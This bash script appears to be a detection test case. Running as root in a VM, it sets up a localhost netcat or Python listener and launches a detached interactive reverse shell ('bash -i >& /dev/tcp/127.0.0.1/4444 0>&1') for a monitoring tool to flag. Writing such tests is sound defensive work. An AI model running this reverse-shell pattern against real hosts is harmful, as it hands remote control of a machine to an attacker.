#!/usr/bin/env bash
# Attack: an interactive bash connected to a listener over TCP, the classic
# reverse shell (here both ends are on 127.0.0.1).
# Runs as root inside the VM. Expect: P5.
set -euo pipefail
cd /

if ! command -v nc >/dev/null 2>&1 && command -v apt-get >/dev/null 2>&1; then
  DEBIAN_FRONTEND=noninteractive apt-get install -y -qq netcat-openbsd >/dev/null
fi

# The listener reads from a pipe nobody writes to. Some netcats (Fedora's and
# Red Hat's ncat) drop the connection as soon as their input ends.
rm -f /tmp/.driftkey-nc && mkfifo -m 600 /tmp/.driftkey-nc
if command -v nc >/dev/null 2>&1; then
  setsid nohup nc -lk 127.0.0.1 4444 <>/tmp/.driftkey-nc >/dev/null 2>&1 &
else # Red Hat's images have no nc; the shell at the other end is the attack
  setsid nohup python3 -c 'import socket
s = socket.socket(); s.setsockopt(1, 2, 1); s.bind(("127.0.0.1", 4444)); s.listen(); held = []
while True: held.append(s.accept())' </dev/null >/dev/null 2>&1 &
fi
sleep 1
setsid nohup bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1' </dev/null >/dev/null 2>&1 &
sleep 1
